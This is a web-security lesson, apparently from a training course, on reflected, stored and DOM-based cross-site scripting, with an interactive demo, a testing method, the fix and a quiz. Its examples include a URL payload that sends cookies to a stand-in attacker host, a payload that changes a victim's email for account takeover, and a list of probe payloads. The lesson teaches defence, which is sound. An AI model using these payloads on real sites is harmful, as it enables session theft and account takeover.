---
title: Reflected & Stored XSS
minutes: 30
---

**Cross-site scripting** (XSS) happens when an attacker gets their own JavaScript to run on your site, in your users' browsers. Because it runs on your origin, the same-origin policy is no help: the script can do anything the user can do, read anything the user can see, and change anything on the page.

## Why it happens

The application takes some text and puts it into an HTML page without making sure it stays *text*:

```js
// Express: the search term goes straight into the HTML
app.get('/search', (req, res) => {
  res.send(`<h1>Results for ${req.query.q}</h1>`);   // ❌
});
```

Search for `shoes` and the page says *Results for shoes*. Search for this instead:

```text
/search?q=<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">
```

The browser can't tell the developer's HTML from the attacker's. It sees an `<img>` tag, fails to load `x`, and runs the `onerror` handler.

## The three kinds of XSS

| Type | Where the payload lives | How the victim gets hit |
| --- | --- | --- |
| **Reflected** | In the request (usually the URL) | The attacker sends the victim a link |
| **Stored** | In the database (a comment, a profile name, a product review) | Anyone who views the page, with no link needed |
| **DOM-based** | Never touches the server; client-side JS writes it into the page | A link, often with the payload in the `#fragment` |

Stored XSS is usually the most serious: one payload hits every visitor, including administrators.

```playground Stored XSS in a comment box
--- html
<h3>Comments</h3>
<ul id="comments"></ul>
<form id="f">
  <input id="c" size="40" value='<img src=x onerror="document.body.style.background=`crimson`; console.log(`💥 my code runs on your page`)">'>
  <button>Post</button>
</form>
<label><input type="checkbox" id="safe"> Render safely</label>
--- js
const db = ['Great article!', 'Thanks for sharing'];   // pretend this is the server's database

function render() {
  const ul = document.querySelector('#comments');
  ul.innerHTML = '';
  for (const text of db) {
    const li = document.createElement('li');
    if (document.querySelector('#safe').checked) li.textContent = text;   // ✅ stays text
    else li.innerHTML = text;                                             // ❌ becomes HTML
    ul.append(li);
  }
}
document.querySelector('#f').addEventListener('submit', (e) => {
  e.preventDefault();
  db.push(document.querySelector('#c').value);
  render();
});
document.querySelector('#safe').addEventListener('change', render);
render();
```

## What an attacker can actually do

"It can show an alert box" undersells XSS. A real payload can:

- **Act as the user:** send messages, change their email address (then reset their password), make purchases, add an admin account if the victim is an admin. This works even with `HttpOnly` cookies, because requests from the page carry the cookies automatically.
- **Steal data:** read anything on the page or fetch any API the user can reach, then send it to the attacker's server.
- **Steal tokens:** anything in `localStorage` or readable cookies.
- **Phish:** replace the page with a fake login form on the real domain.
- **Log keystrokes:** every key the user types on that page.

```js
// A realistic payload: change the victim's email, then the attacker resets the password.
fetch('/api/account/email', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'attacker@evil.example' }),
});
```

## Finding XSS

1. **Find every place your input is shown back** (you listed these in Module 1's lab).
2. **Inject a unique, harmless marker** like `xss7z<>"'` and search the response for it.
3. **Look at the context it lands in:** between tags? inside an attribute? inside a `<script>`? inside a URL? (The next-but-one lesson is all about contexts.)
4. **See what survived.** Were `<`, `>`, `"` and `'` encoded, removed, or left alone?
5. **Build a payload for that context** and prove execution with something harmless like `console.log(document.domain)`.

Useful payloads to try, from simplest to sneakiest:

```html
<script>console.log(document.domain)</script>
<img src=x onerror=console.log(document.domain)>
<svg onload=console.log(document.domain)>
<details open ontoggle=console.log(document.domain)>
"><img src=x onerror=console.log(1)>
javascript:console.log(document.domain)
```

:::tip Why not just alert(1)?
`alert(1)` is the classic proof, but it's easy to miss which frame or origin ran it, and some apps and browsers block it. `console.log(document.domain)` (or `alert(document.domain)` in a report screenshot) proves *which origin* your code is running on, which is what matters.
:::

## The fix, in one sentence

**Encode output for the context it's written into, and let your framework do it.** React, Vue, Angular, Django, Rails, Jinja, Twig and modern Express templates all escape by default. Most XSS today comes from opting out of that: `dangerouslySetInnerHTML`, `v-html`, `|safe`, `{!! !!}`, `innerHTML`, and building HTML with string concatenation.

```quiz
? A product review containing a script tag is saved and shown to every visitor. What kind of XSS is this?
- Reflected
+ Stored
- DOM-based
> The payload is stored on the server and served to everyone who views the page.

? The session cookie is HttpOnly. Can an XSS payload still change the victim's email address?
+ Yes, requests it makes from the page carry the cookie automatically
- No, it can't read the cookie so it can't act as the user
> HttpOnly stops theft of the cookie, not use of it from inside the page.

? Why test with a marker like xss7z<>"' before trying a real payload?
- It's faster to type
+ It shows where your input lands and which special characters survive, so you can build the right payload
- Payloads are illegal but markers aren't
> Know the context and the filters first, then build the payload.
```
